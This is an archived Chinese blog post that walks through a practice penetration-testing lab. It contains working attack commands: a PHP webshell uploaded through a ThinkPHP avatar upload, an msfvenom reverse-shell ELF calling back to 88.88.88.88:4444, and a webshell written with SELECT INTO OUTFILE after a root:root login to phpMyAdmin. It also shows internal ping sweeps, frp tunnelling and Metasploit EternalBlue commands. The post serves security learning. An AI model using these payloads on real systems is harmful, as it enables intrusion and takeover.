---
title: 渗透靶场日记 02
author: 1nv-qaq
blog_name: 『1nv_qaq's Blog』
blog_url: https://yinwww.wang/
source_url: https://yinwww.wang/2024/11/25/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002
published_at: '2024-11-25'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- 渗透测试
summary: 复健另一套渗透靶场🎯 网络拓扑结构如下： 门户网站192.168.1.54，nmap扫一下 dirsearch扫入口点python3 dirsearch.py -u 192.168.1.54 -F -e php 得到/shop，ThinkPHP5.0，修改头像上传图片的地方就有文件上传的漏洞，1.png写一句话马进去...
license: 版权归原作者所有
content_hash: sha256:474bff27f36e776e2279d2c206fe64d1771887fe0ad42726561a4abb8078e49f
---

> **原文标题**：渗透靶场日记 02
> **作者 / 博客**：1nv-qaq（[『1nv_qaq's Blog』](https://yinwww.wang/)）
> **原文链接**：<https://yinwww.wang/2024/11/25/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002>
> **发布日期**：2024-11-25 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

复健另一套渗透靶场🎯

网络拓扑结构如下：

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/01.png)

门户网站`192.168.1.54`，`nmap`扫一下

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/02.png)

dirsearch扫入口点`python3 dirsearch.py -u 192.168.1.54 -F -e php`

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/03.png)

得到`/shop`，`ThinkPHP5.0`，修改头像上传图片的地方就有文件上传的漏洞，`1.png`写一句话马进去

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/04.png)

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/05.png)

改后缀为`.php`重发包，响应数据包看到上传路径`/shop/upload/avator/20241111191152329.php`

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/06.png)

`AntSword`连上看看操作系统版本信息

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/07.png)

接着想利用`msfconsole`写个`shell.elf`进去（`4444`端口，本地kali ip为`88.88.88.88`）

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/08.png)

```
msfvenom -p linux/x86/meterpreter/reverse_tcp lhost=88.88.88.88 lport=4444 -f elf > shell.elf
```

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/09.png)

`shell.elf`传到`/var/www/html/shop/upload/avator/`目录下

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/10.png)

赋权限执行后，`MSF`成功接收`shell`

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/11.png)

接着扫内网存活情况，仍然传到`/var/www/html/shop/upload/avator/`目录下

`IPscan.sh`

```
#!/bin/bash
for ip in 192.168.1.{1..254}
do
    ping $ip -c 1 &> /dev/null
        if [ $? -eq 0 ];then
            echo "$ip is alive .... " > ip_result.txt
            echo $ip is alive ....
        fi
done
```

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/12.png)

扫到`192.168.1.182`IP，猜测对应网络拓扑中的“数据库服务器”

`NetScan.sh`

```
#!/bin/bash
for ip in 192.168.{1..10}.1
do
    ping $ip -c 1 &> /dev/null
        if [ $? -eq 0 ];then
            echo "$ip is alive .... " > ip_result.txt
            echo $ip is alive ....
        fi
done
```

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/13.png)

发现存活网段`192.168.2.0/24`，改一下`IPscan.sh`扫2段网络

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/14.png)

`.106`和`.201`猜测对应网络拓扑中主机A与主机B

传`frpc`和`frpc.ini`搭建内网隧道

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/15.png)

和上一套渗透一样，`vim /etc/proxychains.conf`开启`dynamic_chain`添加`socks5 127.0.0.1 9998`

使用代理`nmap`扫描

`192.168.1.182`的开放端口`proxychains4 nmap -Pn -sT 192.168.1.182`，开放`22`、`80`、`3306`端口

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/16.png)

`192.168.2.106`的开放端口`proxychains4 nmap -Pn -sT 192.168.2.106`，`80`，`135`，`139`，`445`，`3306`，`3389`端口开放

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/17.png)

`firefox`配置代理，登进`192.168.2.106:80`内网

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/18.png)

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/19.png)

`proxychain python3 dirsearch.py -u 192.168.2.106:80 -e *`

扫到`/phpmyadmin`路由

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/20.png)

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/21.png)

弱密码`root:root`登入，在`typecho`数据库执行`select @@basedir`查看数据库安装路径

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/22.png)

发现是`phpstudy`建的站，去`www`目录下写马

```
select '<?php @eval($_POST[cmd]);?>' into outfile 'c:/phpstudy/www/11.php';
```

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/23.png)

成功上线

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/24.png)

`192.168.2.201`的开放端口`proxychains4 nmap -Pn -sT 192.168.2.201`

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/25.png)

`445`端口开放怀疑存在永恒之蓝（ms17010）漏洞，首先检测是否存在

```
proxychains msfconsole
use auxiliary/scanner/smb/smb_ms17_010
set rhosts 192.168.2.201
run
```

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/26.png)

打完收工

```
use exploit/windows/smb/ms17_010_eternalblue
set lhost 88.88.88.88
set rhosts 192.168.2.201
set payload windows/x64/meterpreter/bind_tcp
run
```

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/27.png)

漏洞都有点入门级别了，打着玩了就当

![img](https://pub-624516a8d051462080df06b1964d2889.r2.dev/%E6%B8%97%E9%80%8F%E9%9D%B6%E5%9C%BA%E6%97%A5%E8%AE%B0%2002/28.png)
